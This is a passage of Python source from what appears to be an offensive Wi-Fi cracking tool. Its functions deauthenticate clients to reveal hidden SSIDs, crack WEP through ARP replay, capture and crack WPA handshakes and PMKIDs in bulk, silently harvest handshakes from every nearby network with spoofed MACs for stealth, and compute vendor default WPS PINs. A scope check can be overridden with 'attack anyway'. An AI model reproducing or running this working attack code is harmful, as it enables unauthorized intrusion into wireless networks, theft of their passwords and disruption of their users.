    the name is what makes name-derived cracking and online WPA3-SAE possible on a
    cloaked network."""
    iface = state["iface"]
    bssid = ap["bssid"]
    if six_ghz_blocked(ap, "hidden-SSID reveal", iface):
        return None
    if _warn_if_no_tx(iface, ap):
        info("the reveal needs a deauth, which can't transmit on this channel.")
        return None
    prefix = os.path.join(state["workdir"], "decloak")
    for old in glob.glob(prefix + "-*"):
        try:
            os.remove(old)
        except OSError:
            pass
    _tune_iface(iface, ap)
    rf_audit(state, "hidden-ssid-reveal", bssid, ap.get("channel"))
    info(f"revealing hidden SSID on {bssid} ({channel_detail(ap)}) — deauthing "
         f"clients to force a reconnect. {CYAN}Ctrl-C to stop.{RESET}")
    proc = subprocess.Popen(
        ["airodump-ng", *_airodump_lock_args(ap), "--bssid", bssid,
         "--write", prefix, "--output-format", "csv", "--write-interval", "1",
         iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True)
    found = None
    try:
        for rem in range(secs, 0, -1):
            _blast_deauth(iface, bssid, "FF:FF:FF:FF:FF:FF",
                          state.get("deauth_burst", 4), _ap_clients(state, ap))
            csvf = _newest_csv(prefix)
            if csvf:
                for a in parse_airodump_csv(csvf)[0]:
                    if a.get("bssid", "").upper() == bssid.upper():
                        e = (a.get("essid") or "").strip().strip("\x00")
                        if e and e not in ("<hidden>", "(null)"):
                            found = e
                        break
            if found:
                break
            print(f"\r  {GHOST}revealing hidden SSID … {rem:3d}s{RESET}  ",
                  end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        _stop(proc)
        print()
    if found:
        ok(f"revealed ESSID: {BOLD}{NEON_GREEN}{found}{RESET}")
        ap["essid"] = found                 # downstream attacks now have the name
        return found
    warn("couldn't reveal the SSID — no client reassociated in the window "
         "(try again when a device is active on it).")
    return None


def wep_attack(state, ap):
    """Crack WEP. WEP is broken by the IV statistical attack, NOT by handshake/
    PMKID cracking — so this is its own path: airodump captures on the AP's channel
    while aireplay fake-authenticates and REPLAYS ARP to force a heavy IV stream,
    and aircrack-ng (PTW) runs on the growing capture until it recovers the key.
    Needs injection. Honest (no-fake): a WEP net with no traffic and no client to
    source an ARP can stall — that's reported, never a faked key; success is a real
    aircrack-ng 'KEY FOUND'. Returns the key (hex, no colons) or None."""
    iface = state["iface"]
    bssid = ap["bssid"]
    if not (shutil.which("aireplay-ng") and shutil.which("aircrack-ng")):
        warn("WEP needs the aircrack-ng suite (aireplay-ng + aircrack-ng).")
        return None
    if injection_blocked(state, "WEP"):
        return None
    if six_ghz_blocked(ap, "WEP", iface):
        return None
    if _warn_if_no_tx(iface, ap):
        info("WEP's IV flood needs to transmit on this channel — not possible here.")
        return None
    _tune_iface(iface, ap)
    _boost_tx(iface)
    prefix = os.path.join(state["workdir"], _capture_name(ap, "wep"))
    for old in glob.glob(prefix + "*"):
        try:
            os.remove(old)
        except OSError:
            pass
    rf_audit(state, "wep-crack", bssid, ap.get("channel"),
             detail=(ap.get("essid") or ""))
    tmo = ask_int("WEP timeout secs (0 = until cracked / Ctrl-C, max 1h)",
                  0, 3600, default=0) or 10 ** 9
    mymac = get_mac(iface) or "00:11:22:33:44:55"
    info(f"WEP on {BOLD}{ap.get('essid') or bssid}{RESET} — fake-auth + ARP replay "
         f"→ PTW crack. {CYAN}Ctrl-C to stop.{RESET}")
    procs = []
    key = None
    try:
        dump = subprocess.Popen(
            ["airodump-ng", *_airodump_lock_args(ap), "--bssid", bssid,
             "-w", prefix, "--output-format", "pcap,csv",
             "--write-interval", "2", iface],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True)
        procs.append(dump)
        time.sleep(2)
        # Keep the AP accepting our injected frames (association), then flood IVs
        # by replaying a captured ARP. A deauth sources an ARP when a client is on.
        procs.append(subprocess.Popen(
            ["aireplay-ng", "--fakeauth", "30", "-o", "1", "-q", "10",
             "-a", bssid, "-h", mymac, iface],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True))
        procs.append(subprocess.Popen(
            ["aireplay-ng", "--arpreplay", "-b", bssid, "-h", mymac, iface],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True))
        _blast_deauth(iface, bssid, "FF:FF:FF:FF:FF:FF",
                      state.get("deauth_burst", 4), _ap_clients(state, ap))
        deadline = time.time() + tmo
        ivs = 0
        while time.time() < deadline:
            time.sleep(8)
            caps = sorted(glob.glob(prefix + "*.cap"), key=os.path.getmtime)
            if not caps:
                caps = sorted(glob.glob(prefix + "*.ivs"), key=os.path.getmtime)
            if not caps:
                continue
            cap = caps[-1]
            out = capture(["aircrack-ng", "-b", bssid, cap], timeout=40)
            mi = re.search(r"\b(\d+)\s+IVs\b", out)
            if mi:
                ivs = int(mi.group(1))
            m = re.search(r"KEY FOUND!\s*\[\s*([0-9A-Fa-f:]+)", out)
            if m:
                key = m.group(1).replace(":", "")
                break
            print(f"\r  {GHOST}WEP: {ivs} IVs collected — cracking as they grow …"
                  f"{RESET}  ", end="", flush=True)
    except KeyboardInterrupt:
        warn("WEP attack stopped")
    finally:
        for p in procs:
            _stop(p)
        print()
    if key:
        ok(f"{BOLD}{GREEN}WEP KEY: {key}{RESET} {GHOST}(aircrack-ng PTW){RESET}")
        save_wps_result(state["workdir"], ap.get("essid"), bssid, "", key)
        notify("LANCUT — WEP key", f"{ap.get('essid') or bssid}: {key}")
        return key
    warn("no WEP key recovered — not enough IVs (idle network / no ARP to replay). "
         "Run it longer with an active client, or ensure a client is present to "
         "source an ARP for the replay.")
    return None


def do_auto(state):
    """One-key end-to-end: acquire a capture (PMKID or handshake) then crack.
    One target, or batch every in-scope AP with clients."""
    if ask("targets: [o]ne AP or [a]ll in-scope (batch)?",
           default="o").strip().lower().startswith("a"):
        do_batch(state)        # capture every in-scope WPA AP with clients
        return
    ap, client = pick_target(state)
    if ap is None:
        return
    tools = state["tools"]
    print()
    info(f"target : {BOLD}{ap['essid']}{RESET} "
         f"({ap['bssid']}, {channel_detail(ap)})")
    info(f"client : {BOLD}{client}{RESET}")
    rec = recommend_attack(ap, state)
    info(f"advise : {BOLD}{rec['attack']}{RESET} "
         f"({rec['confidence']}% likely fastest) {GHOST}— {rec['why']}{RESET}")

    # WPA3: pure SAE has no offline 4-way/PMKID — route it to the online SAE
    # attack instead of futilely capturing. Transition is labelled then proceeds
    # through the normal (WPA2 4-way) capture path.
    if attack_route(state, ap):
        ask("press Enter to return to the panel", default="")
        return

    # Adapt to the card. PMKID is NOT injection-free (hcxdumptool transmits to
    # solicit it) and deauth obviously isn't — so on a non-injecting card the
    # ONLY working path is passive capture: wait for a device to (re)connect.
    no_inject = state.get("injection") is False
    if no_inject:
        info("this card can't inject — Auto-attack uses PASSIVE capture (the "
             "only path that works here): it waits for a device to reconnect to "
             "the target, then cracks the handshake. PMKID / deauth / WPS need "
             "an injection-capable adapter.")

    cap = None
    # Phase 1 — clientless PMKID. It must TRANSMIT association frames, so it only
    # helps when injection works; skip it entirely on a non-injecting card.
    if not no_inject and tools["hcxdumptool"] and ask(
            "phase 1: try clientless PMKID first? [Y/n]",
            default="y").lower().startswith("y"):
        pm = run_pmkid(state, 25, ap)
        if pm and convert_to_hc22000(pm, tools, state):
            cap = pm
            ok("PMKID material captured — going straight to cracking")
        else:
            info("no PMKID — falling back to handshake capture")

    # Phase 2 — handshake capture. Passive (listen only) when the card can't
    # inject, active (deauth) when it can.
    if cap is None:
        info(f"phase 2: capturing WPA handshake "
             f"({'passive listen' if no_inject else 'deauth'}) …")
        cap = capture_handshake(state["iface"], ap, client,
                                state["cap_timeout"], state["workdir"],
                                burst=state["deauth_burst"], passive=no_inject,
                                clients=_ap_clients(state, ap))

    # Phase 3 — smart crack.
    if cap:
        print()
        info("phase 3: smart crack pipeline …")
        smart_crack(state, cap)
    else:
        warn("no capture acquired — nothing to crack")
    ask("press Enter to return to the panel", default="")


def do_harvest(state):
    """Passive wide-net collector: channel-hop across the whole band listening
    (ZERO transmission) and save EVERY handshake + PMKID from EVERY AP that a
    device happens to connect to. Leave it running — the longer it sits, the
    more it catches. Works on any card (listen-only), max OPSEC."""
    print()
    info(f"{BOLD}PASSIVE HARVEST{RESET} — channel-hopping across the band, "
         f"listening only ({BOLD}zero transmission{RESET}). Saves a handshake / "
         f"PMKID whenever ANY device connects to ANY nearby AP. The longer it "
         f"runs, the more keys you collect. {CYAN}Ctrl-C to stop.{RESET}")
    mac = get_mac(state["iface"]) or "?"
    if _mac_hidden(state, mac):
        info(f"OPSEC: MAC {NEON_GREEN}spoofed{RESET} ({mac}) · invisible")
    else:
        warn(f"MAC {RED}not spoofed{RESET} ({mac}) — Settings → k for stealth")
    secs = ask_int("harvest seconds (0 = until Ctrl-C, max 1h)", 0, 3600, default=0)
    secs = secs or 10 ** 9
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    prefix = os.path.join(state["workdir"], f"harvest_{ts}")
    cap = f"{prefix}-01.cap"
    csv = f"{prefix}-01.csv"
    band = state.get("band", "bg")
    # No -c (channel-hop every channel), no --bssid (every AP), no deauth = silent.
    proc = subprocess.Popen(
        ["airodump-ng"] + _airodump_band_args(state["iface"], band) +
        ["-w", prefix, "--output-format", "pcap,csv", state["iface"]],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    try:
        for r in range(secs, 0, -1):
            aps, _ = parse_airodump_csv(csv) if os.path.exists(csv) else ([], [])
            size = os.path.getsize(cap) // 1024 if os.path.exists(cap) else 0
            tag = f"{r}s left" if r <= 86400 else "harvesting…"
            print(f"\r  {DIM}{tag} · {NEON_GREEN}{len(aps)}{RESET}{DIM} APs seen · "
                  f"{size} KB captured — {CYAN}Ctrl-C to stop{DIM}{RESET}   ",
                  end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        _stop(proc)
    if not os.path.exists(cap):
        warn("nothing captured")
        ask("press Enter to return to the panel", default="")
        return
    # Count networks that actually produced a crackable handshake.
    out = capture(["aircrack-ng", cap], timeout=600)  # big pcaps can be slow
    hs = len(re.findall(r"WPA \(\d+ handshake", out)) if out else 0
    ok(f"harvest saved → {BOLD}{os.path.basename(cap)}{RESET} "
       f"({os.path.getsize(cap) // 1024} KB)")
    if hs:
        ok(f"{BOLD}{NEON_GREEN}{hs}{RESET} network(s) with a usable handshake")
        _offer_crack(state, cap, "crack this harvest now? [Y/n]")
    else:
        info("no complete handshake yet — re-run harvest to keep collecting "
             "(PMKIDs convert via Convert → hashcat, 6).")
    ask("press Enter to return to the panel", default="")


def do_silent(state):
    """Max-OPSEC, one key: listen with ZERO transmission until a device
    (re)connects, grab the WPA handshake, then crack it offline. Works on ANY
    vendor — the AP never sees you (no deauth, no probes, nothing sent).
    Choose one target, or a wide-net harvest across every AP."""
    if ask("scope: [o]ne target or [w]ide-net harvest (every AP)?",
           default="o").strip().lower().startswith("w"):
        do_harvest(state)      # same zero-TX engine, all APs
        return
    print()
    info(f"{BOLD}SILENT capture{RESET} — you transmit {BOLD}nothing{RESET}. We "
         f"sit on the target and wait for a device to connect/reconnect, grab "
         f"the WPA handshake, then crack it offline. The AP never sees you — "
         f"works on {BOLD}every vendor{RESET}, not just WPS-vulnerable ones.")
    mon = state.get("_mon")
    mac = get_mac(state["iface"]) or "?"
    if bool(getattr(mon, "spoofed", False)) or _is_laa(mac):
        desc = getattr(mon, "spoof_desc", "") if mon else ""
        info(f"OPSEC: MAC {NEON_GREEN}spoofed{RESET} ({mac}"
             f"{'; ' + desc if desc else ''}) · zero TX · invisible to the AP")
    else:
        warn(f"MAC {RED}not spoofed{RESET} ({mac}) — turn on Randomize MAC "
             f"(settings → k) for full stealth")

    if not state.get("aps"):
        warn("no scan yet — running a passive scan first (listen-only, silent)")
        do_scan(state)
        if not state.get("aps"):
            return

    # Prefer busy WPA APs — a client must (re)connect for a handshake to happen.
    counts = {}
    for s in state.get("stations", []):
        counts[s["bssid"].upper()] = counts.get(s["bssid"].upper(), 0) + 1
    wpa = [a for a in state["aps"] if "WPA" in a.get("privacy", "")]
    wpa.sort(key=lambda a: (counts.get(a["bssid"].upper(), 0), _ap_power(a)),
             reverse=True)
    if not wpa:
        warn("no WPA networks in range yet — scan again or move closer")
        ask("press Enter to return to the panel", default="")
        return

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}PICK A TARGET{RESET} "
          f"{GHOST}(busier = catches a handshake sooner){RESET}")
    print(f"    {BOLD}{'#':>2}  {'PWR':>4}  {'CLIENTS':>7}  {'CH':>3}  "
          f"{'BSSID':<17}  ESSID{RESET}")
    for i, a in enumerate(wpa, 1):
        nc = counts.get(a["bssid"].upper(), 0)
        ctag = f"{NEON_GREEN}{nc:>7}{RESET}" if nc else f"{GHOST}{0:>7}{RESET}"
        print(f"    {NEON_CYAN}{i:>2}{RESET}  {a.get('power', '?'):>4}  {ctag}  "
              f"{a.get('channel', '?'):>3}  {a['bssid']:<17}  "
              f"{NEON_PURPLE}{a.get('essid', '?')}{RESET}")
    ap = wpa[ask_int("select target ([Enter] = best, #1)", 1, len(wpa),
                     default=1) - 1]
    if not scope_ok(state, ap):
        ask("press Enter to return to the panel", default="")
        return
    if counts.get(ap["bssid"].upper(), 0) == 0:
        info("no clients seen on this AP yet — passive capture only fires when a "
             "device connects, so a quiet AP can take a while. A busy one is "
             "much faster.")

    tmo = ask_int("listen seconds (0 = until Ctrl-C — passive can take a while)",
                  0, 3600, default=0)
    tmo = tmo or 10 ** 9
    cap = capture_handshake(state["iface"], ap, "FF:FF:FF:FF:FF:FF", tmo,
                            state["workdir"], passive=True)
    if cap and has_crackable(cap, ap["bssid"]):
        print()
        ok("handshake captured silently — cracking it offline now")
        smart_crack(state, cap)
    else:
        warn("no handshake yet (no device reconnected in that window)")
        info("tip: pick a busier AP, listen longer, or move/aim your antenna "
             "closer so you hear the client's frames too.")
    ask("press Enter to return to the panel", default="")


def _strongest_client(clients):
    """MAC of the strongest associated client, or broadcast if none."""
    best, bp = None, -999
    for s in clients:
        try:
            p = int(s.get("power", -999))
        except (ValueError, TypeError):
            p = -999
        if p > bp:
            bp, best = p, s
    return best["mac"] if best else "FF:FF:FF:FF:FF:FF"


def do_batch(state):
    """Capture handshakes from every in-scope WPA AP with clients, in one run."""
    if not state.get("aps"):
        warn("no scan yet — running one first")
        do_scan(state)
        if not state.get("aps"):
            return

    # Best targets: WPA, in scope, with at least one associated client.
    targets = []
    for a in state["aps"]:
        if "WPA" not in a.get("privacy", "") or not in_scope(state, a):
            continue
        clients = [s for s in state["stations"]
                   if s["bssid"].upper() == a["bssid"].upper()]
        if clients:
            targets.append((a, clients))
    targets.sort(key=lambda t: _ap_power(t[0]), reverse=True)

    if not targets:
        warn("no in-scope WPA APs with associated clients to batch "
             "(scan with active discovery, or set scope)")
        ask("press Enter to return to the panel", default="")
        return

    info(f"{BOLD}{len(targets)}{RESET} target(s) queued for batch capture")
    for a, cl in targets:
        print(f"    {GHOST}· {a['essid']:<24} {a['bssid']}  "
              f"{fmt_channel(a):>6}  {len(cl)} client(s){RESET}")
    per_to = ask_int("seconds to spend per AP (15-300)", 15, 300, default=45)
    crack_after = ask("smart-crack each capture as it lands? [y/N]",
                      default="n").lower().startswith("y")

    captured, aborted = [], False
    for idx, (a, cl) in enumerate(targets, 1):
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}[{idx}/{len(targets)}]{RESET} "
              f"{NEON_PURPLE}{a['essid']}{RESET} "
              f"{GHOST}({a['bssid']}, {channel_detail(a)}){RESET}")
        client = _strongest_client(cl)
        try:
            cap = capture_handshake(state["iface"], a, client, per_to,
                                    state["workdir"], burst=state["deauth_burst"],
                                    clients=_ap_clients(state, a))
        except KeyboardInterrupt:
            if ask("\nstop the whole batch? [y/N]",
                   default="n").lower().startswith("y"):
                aborted = True
                break
            continue
        if cap and has_crackable(cap, a["bssid"]):
            ok(f"handshake captured for {a['essid']}")
            captured.append((a, cap))
            if crack_after:
                smart_crack(state, cap)
        else:
            warn(f"no handshake for {a['essid']} this round")

    print()
    ok(f"batch {'aborted' if aborted else 'complete'}: "
       f"{len(captured)}/{len(targets)} handshakes captured")
    if captured and not crack_after and ask(
            "smart-crack all captured handshakes now? [y/N]",
            default="n").lower().startswith("y"):
        for a, cap in captured:
            print(f"\n  {NEON_PINK}▌{RESET} cracking {NEON_PURPLE}"
                  f"{a['essid']}{RESET}")
            smart_crack(state, cap)
    ask("press Enter to return to the panel", default="")


def _cap_for_ap(state, ap):
    """Best EXISTING capture file that holds THIS AP's data, or None. Matches
    first by the capture-name BSSID tag (fast — covers panel-made .cap/PMKID
    files), then falls back to a real has_handshake scan (covers harvest pcaps
    and externally-named captures). Richest (largest) match wins — more frames,
    better crack odds. No-fake: a tag match is confirmed by content on fallback,
    and None means we genuinely have nothing for this AP yet."""
    caps = list_captures(state["workdir"])
    if not caps:
        return None
    tag = re.sub(r"[^0-9A-Fa-f]", "", ap.get("bssid", ""))[-6:].upper()
    tagged = [c for c in caps if tag and tag in os.path.basename(c).upper()]
    if tagged:
        return max(tagged, key=os.path.getsize)
    # Fallback content scan — but skip tiny files. A cap holding a real 4-way
    # handshake is never under ~1 KB (pcap header + many frames), and aircrack-ng
    # loops on a 0-byte / malformed file until the timeout, so skipping them is
    # both correct and the thing that keeps this scan fast.
    for c in sorted(caps, key=os.path.getsize, reverse=True):
        try:
            if os.path.getsize(c) < 1024:
                continue
        except OSError:
            continue
        if has_crackable(c, ap["bssid"]):      # handshake OR PMKID (clientless)
            return c
    return None


def _cap_recovered_key(state, cap, essid=None, bssid=None):
    """The cracked passphrase for `cap` from hashcat's potfile, or None. Reads
    the REAL potfile (no cracking here) — used to show honest ✓/✗ per target in
    the batch. Needs hashcat+hcxtools; returns None otherwise (status unknown).

    Attribution order is BSSID first (exact — the hashline's AP MAC), then ESSID,
    then a single-line cap (unambiguous). A multi-AP cap with no BSSID/ESSID match
    returns None (honest 'unknown'), never a guessed key from the wrong AP."""
    tools = state["tools"]
    if not (tools.get("hashcat") and tools.get("hcxpcapngtool")):
        return None
    hc = os.path.splitext(cap)[0] + ".hc22000"
    if not os.path.exists(hc):
        hc = convert_to_hc22000(cap, tools, state) or hc
    if not os.path.exists(hc):
        return None
    lines = [ln for ln in _hc_show(hc).splitlines() if ":" in ln]
    if not lines:
        return None
    want_b = _norm_mac(bssid) if bssid else ""
    if want_b:
        # The caller named an EXACT AP: match that BSSID only. If it isn't in the
        # potfile this AP simply isn't cracked — never fall back to an ESSID match
        # that could hand back a different, same-named AP's key (no-fake).
        for ln in lines:
            if _potline_bssid(ln) == want_b:
                return _parse_potline(ln)[1]
        return None
    for ln in lines:                       # no BSSID given: match this ESSID
        e, pw = _parse_potline(ln)
        if essid and e == essid:
            return pw
    if len(lines) == 1:                    # single-AP cap → unambiguous
        return _parse_potline(lines[0])[1]
    return None                            # multi-AP cap, no match → honest unknown


def do_crack_all(state):
    """Crack EVERY visible, in-scope, PSK-crackable AP you already have a capture
    for — one key, offline, zero transmission. This is the recover-everything pass
    over the whole map: it never fakes a key (real hashcat/aircrack), skips what's
    already in the potfile, and honestly lists targets that still need a capture."""
    tools = state["tools"]
    if not (tools.get("hashcat") or tools.get("aircrack-ng")):
        warn("no cracking engine — install hashcat (GPU) or aircrack-ng (CPU)")
        ask("press Enter to return to the panel", default="")
        return
    absorb_disk_aps(state)                 # pull every past BSSID into the target set
    if not state.get("aps"):
        warn("no scan yet — running one first")
        do_scan(state)
        if not state.get("aps"):
            return

    # Crackable = WPA/WPA2-PSK or WPA2/3 transition (the handshake/PMKID targets).
    # WEP needs the IV attack (different tool), WPA3-SAE/Enterprise/Open/OWE have
    # no offline 4-way PSK — classify_security decides, never the crude string.
    seen, targets = set(), []
    for a in sorted(state["aps"], key=lambda x: _target_score(x, state),
                    reverse=True):
        if classify_security(a)["kind"] not in ("wpa_psk", "transition"):
            continue
        if not in_scope(state, a):
            continue
        b = a["bssid"].upper()
        if b in seen:
            continue
        seen.add(b)
        targets.append(a)

    if not targets:
        warn("no crackable WPA/WPA2 APs in scope on the map")
        info("scan first (1), or widen the scope (c). WEP / WPA3-SAE / Enterprise "
             "/ Open aren't offline-PSK targets, so they're excluded on purpose.")
        ask("press Enter to return to the panel", default="")
        return

    have, missing = [], []
    for a in targets:
        cap = _cap_for_ap(state, a)
        (have if cap else missing).append((a, cap))

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}CRACK ALL (in scope){RESET}")
    info(f"{BOLD}{len(targets)}{RESET} crackable target(s): "
         f"{NEON_GREEN}{len(have)} with a capture{RESET}, "
         f"{NEON_YELLOW}{len(missing)} still need one{RESET}")
    for a, cap in have:
        print(f"    {NEON_GREEN}✓{RESET} {a['essid']:<22} {a['bssid']}  "
              f"{GHOST}{os.path.basename(cap)}{RESET}")
    for a, _ in missing:
        print(f"    {NEON_YELLOW}·{RESET} {a['essid']:<22} {a['bssid']}  "
              f"{GHOST}no capture yet{RESET}")

    if not have:
        warn("none of the crackable targets have a capture yet")
        info("grab one first: Silent capture (z) · Auto-attack (a) · "
             "Capture (2) · PMKID (5), then run this again.")
        ask("press Enter to return to the panel", default="")
        return
    if not ask(f"crack the {len(have)} captured target(s) now? [Y/n]",
               default="y").lower().startswith("y"):
        return

    # ONE batched pipeline over every captured target (shared GPU warm-up + shared
    # wordlist/mask passes), instead of N separate crack runs.
    caps = [cap for _a, cap in have]
    essids = [a.get("essid", "") for a, _ in have]
    bssids = [a.get("bssid", "") for a, _ in have]
    recovered = crack_all_batched(state, caps, essids, bssids)
    cracked, failed = [], []
    for a, cap in have:
        key = (recovered.get(_norm_mac(a.get("bssid")))
               or _cap_recovered_key(state, cap, a.get("essid"), a.get("bssid")))
        if key:
            cracked.append((a["essid"], key))
        else:
            failed.append(a["essid"])

    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}CRACK-ALL SUMMARY{RESET}")
    if cracked:
        print(f"    {BOLD}{'NETWORK':<22}  PASSWORD{RESET}")
        for essid, pw in cracked:
            print(f"    {NEON_PURPLE}{essid:<22}{RESET}  "
                  f"{NEON_GREEN}{BOLD}{pw}{RESET}")
    ok(f"{len(cracked)} cracked · {len(failed)} not cracked · "
       f"{len(missing)} need a capture")
    if failed:
        info("not cracked: " + ", ".join(failed) +
             f" {GHOST}— try Forge (g) a target wordlist or a bigger list{RESET}")
    ask("press Enter to return to the panel", default="")


# ─── engagement scope (keep attacks on authorized targets) ───────────────────
def _operator():
    """Best-effort name of the person running the engagement."""
    return os.environ.get("SUDO_USER") or getpass.getuser()


def in_scope(state, ap):
    """True if no scope is set, or the AP matches an in-scope entry.

    PRECISE by design — scope is an authorization allow-list, so a loose
    substring match (old behaviour: 'net' matching 'Xfinitynet') could wrongly
    mark an out-of-scope AP as authorized. An entry matches when it is:
      • the ESSID, case-insensitive EXACTLY, or a shell-style glob when it
        contains * ? [ (e.g. 'Corp-*' covers 'Corp-Guest' deliberately), or
      • a BSSID — the full MAC, or an OUI/prefix of 4+ hex nibbles.
    Explicit, never accidental."""
    scope = state.get("scope") or []
    if not scope:
        return True
    essid = (ap.get("essid") or "")
    nb = re.sub(r"[^0-9a-f]", "", (ap.get("bssid") or "").lower())
    for s in scope:
        s = (s or "").strip()
        if not s:
            continue
        ns = re.sub(r"[^0-9a-f]", "", s.lower())
        if 4 <= len(ns) == len(s.replace(":", "").replace("-", "")) \
                and nb.startswith(ns):
            return True                       # BSSID full or OUI/prefix
        if any(c in s for c in "*?["):
            if fnmatch.fnmatch(essid.lower(), s.lower()):
                return True                   # explicit ESSID glob
        elif essid.lower() == s.lower():
            return True                       # exact ESSID
    return False


def scope_ok(state, ap):
    """Gate an attack on `ap`: allowed in scope, else require confirmation."""
    if in_scope(state, ap):
        return True
    warn(f"{BOLD}{ap.get('essid', '?')}{RESET} ({ap.get('bssid', '?')}) is "
         f"{RED}OUT OF SCOPE{RESET}")
    return ask("attack anyway? [y/N]", default="n").lower().startswith("y")


# ─── WPS / Pixie-Dust (reaver + bully) ───────────────────────────────────────
def _wps_checksum(seed):
    """Standard WPS PIN checksum digit for a 7-digit seed (int)."""
    accum, t = 0, int(seed)
    while t:
        accum += 3 * (t % 10)
        t //= 10
        accum += t % 10
        t //= 10
    return (10 - accum % 10) % 10


def _wps_full_pin(seed):
    """Build a valid 8-digit WPS PIN from a 7-digit seed (int)."""
    seed %= 10000000
    return "%07d%d" % (seed, _wps_checksum(seed))


# Factory-default WPS PINs documented across many routers/vendors.
WPS_DEFAULT_PINS = [
    "12345670", "00000000", "01234567", "12345678", "11111111",
    "11111117", "22222222", "33333333", "44444444", "55555555",
    "66666666", "77777777", "88888888", "99999999", "10000000",
    "20000000", "12340000", "11223344", "31415926", "19700101",
    "25923794", "35407916", "20172527", "08808808", "40404040",
    "12121212", "11867722", "64680000", "68538965", "87654325",
]


# --- Real vendor PIN algorithms (same math as wpspin / airgeddon) -----------
def _dlink_seed(mac):
    """D-Link default-PIN algorithm from the 48-bit MAC integer."""
    pin = (mac & 0xFFFFFF) ^ 0x55AA55
    pin ^= (((pin & 0xF) << 4) + ((pin & 0xF) << 8) + ((pin & 0xF) << 12) +
            ((pin & 0xF) << 16) + ((pin & 0xF) << 20))
    pin %= 10000000
    if pin < 1000000:
        pin += ((pin % 9) * 1000000) + 1000000
    return pin


def _asus_seed(b):
    """ASUS default-PIN algorithm from the 6 MAC bytes."""
    return int("".join(str((b[i % 6] + b[(i + 1) % 6]) % 10) for i in range(7)))


def _airocon_seed(b):
    """Airocon-Realtek default-PIN algorithm from the 6 MAC bytes."""
    pin = (b[0] + b[1]) % 10
    for x, y in ((5, 0), (4, 5), (3, 4), (2, 3), (1, 2), (0, 1)):
        pin = pin * 10 + ((b[x] + b[y]) % 10)
    return pin


def _easybox_seed(hexmac):
    """EasyBox (Stefan Viehböck) default-PIN seed from the last 4 hex of the MAC.

    Ported byte-for-byte from airgeddon's calculate_easybox_algorithm and
    VERIFIED identical to it across 300+ BSSIDs (incl. the %16-on-the-whole-sum
    behaviour of its K1/K2). Covers EasyBox / Vodafone-style routers."""
    s = hexmac[-4:]
    hd = [int(c) for c in ("%04d" % int(s, 16))[-4:]]   # decimal digits of dec(s)
    hx = [int(c, 16) for c in s]                         # the 4 hex nibbles
    K1 = (hd[0] + hd[1] + hx[2] + hx[3]) % 16
    K2 = (hx[0] + hx[1] + hd[2] + hd[3]) % 16
    X1, X2, X3 = K1 ^ hd[3], K1 ^ hd[2], K1 ^ hd[1]
    Y1, Y2 = K2 ^ hx[1], K2 ^ hx[2]
    Z1, Z2 = hx[2] ^ hd[3], hx[3] ^ hd[2]
    val = int(f"{X1}{X2}{Y1}{Y2}{Z1}{Z2}{X3}", 16)
    return int(("%08d" % val)[-7:])


def _arcadyan_pin(serial4, bssid_last4):
    """Arcadyan / Vodafone default WPS PIN from a 4-digit serial + last 4 hex of
    the BSSID. Ported from airgeddon's calculate_arcadyan_algorithm and VERIFIED
    byte-identical to it. Needs the real serial (from wash -j) — never guessed."""
    b4 = bssid_last4.lower()
    if b4 == "0000":
        wan = "fffe"
    elif b4 == "0001":
        wan = "ffff"
    else:
        wan = "%04x" % (int(b4, 16) - 2)
    s = [int(c, 16) for c in serial4]
    w = [int(c, 16) for c in wan]
    K1 = (s[0] + s[1] + w[2] + w[3]) % 16
    K2 = (s[2] + s[3] + w[0] + w[1]) % 16
    D1, D2 = K1 ^ s[3], K1 ^ s[2]
    D3, D4 = K2 ^ w[1], K2 ^ w[2]
    D5, D6 = s[3] ^ w[2], s[2] ^ w[3]
    D7 = K1 ^ s[1]
    val = int(f"{D1:X}{D2:X}{D3:X}{D4:X}{D5:X}{D6:X}{D7:X}", 16)
    return _wps_full_pin(val % 10000000)


# Per-OUI known-PIN database (documented default PINs for routers that ship a
# static/generic PIN) — covers every vendor that HAS a known default. The panel
# bundles its own copy next to the script (so it works with or without airgeddon)
# and also reads a user-editable file you can expand with any vendor. All optional
# data sources, never a hard dependency.
try:
    _PANEL_DIR = os.path.dirname(os.path.abspath(__file__))
except NameError:
    _PANEL_DIR = os.getcwd()
KNOWN_PIN_DBS = [
    os.path.join(_PANEL_DIR, "known_pins.db"),          # bundled + user additions
    os.path.expanduser("~/.config/lancut/known_pins.db"),  # user's own file
    "/usr/share/airgeddon/known_pins.db",
    os.path.expanduser("~/.cache/airgeddon/known_pins.db"),
]
_KNOWN_PIN_CACHE = None
# airgeddon format: PINDB["AABBCC"]="12345670 00000000"
_PINDB_RX = re.compile(r'PINDB\["?([0-9A-Fa-f]{6})"?\]="([0-9 ]+)"')
# simple user format: AABBCC 12345670 [00000000 ...]  (colons/dashes allowed)
_SIMPLE_RX = re.compile(r'^\s*([0-9A-Fa-f]{2}[:-]?[0-9A-Fa-f]{2}[:-]?'
                        r'[0-9A-Fa-f]{2})\s+([0-9 ]+)\s*$')


def _load_known_pins():
    """Parse every known-PIN db into {OUI: [pins]}. Accepts the airgeddon
    `PINDB[..]=..` format and a simple `AABBCC 12345670` line format so a user
    can add any vendor. Only real 8-digit numeric PINs are kept."""
    global _KNOWN_PIN_CACHE
    if _KNOWN_PIN_CACHE is not None:
        return _KNOWN_PIN_CACHE
    db = {}

    def add(oui, pins_str):
        oui = re.sub(r"[^0-9A-Fa-f]", "", oui).upper()
        if len(oui) != 6:
            return
        for p in pins_str.split():
            if len(p) == 8 and p.isdigit():
                db.setdefault(oui, [])
                if p not in db[oui]:
                    db[oui].append(p)

    for path in KNOWN_PIN_DBS:
        try:
            with open(path, encoding="utf-8", errors="ignore") as fh:
                for line in fh:
                    if line.lstrip().startswith("#"):
                        continue
                    m = _PINDB_RX.search(line)
                    if m:
                        add(m.group(1), m.group(2))
                        continue
